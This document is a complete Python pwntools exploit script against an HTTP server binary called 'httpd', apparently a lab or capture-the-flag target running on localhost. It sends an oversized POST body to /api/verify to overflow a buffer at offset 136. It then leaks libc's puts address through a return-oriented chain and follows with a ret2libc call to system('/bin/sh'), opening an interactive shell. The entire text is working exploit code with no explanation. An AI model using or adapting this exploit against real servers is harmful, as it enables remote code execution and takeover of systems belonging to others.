#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./httpd', checksec=False)
libc = elf.libc
HOST, PORT = '127.0.0.1', 18080

OFFSET = 136

# gadgets
pop_rdi = elf.sym.gadget_pop_rdi_ret
ret = elf.sym.gadget_ret

def payload(*chain):
    return flat({OFFSET: chain})

def post(io, body):
    io.send(b'POST /api/verify HTTP/1.1\r\nHost: localhost\r\n'
            + f'Content-Length: {len(body)}\r\n\r\n'.encode() + body)
    io.recvuntil(b'Verification submitted.\n')

io = remote(HOST, PORT)

# Stage 1: Leak libc
post(io, payload(ret,
                 pop_rdi,
                 elf.got.puts,
                 elf.plt.puts,
                 elf.sym.handle_one)
    )
leak = u64(io.recvline().strip(b'\n').ljust(8, b'\0'))
libc.address = leak - libc.sym.puts
log.success(f'puts = {leak:#x}, libc = {libc.address:#x}')

# Stage 2: ret2libc
post(io, payload(pop_rdi,
                 next(libc.search(b'/bin/sh\0')),
                 libc.sym.system, libc.sym.exit))
io.sendline(b'echo SHELL_OK; id; exit')
io.interactive()
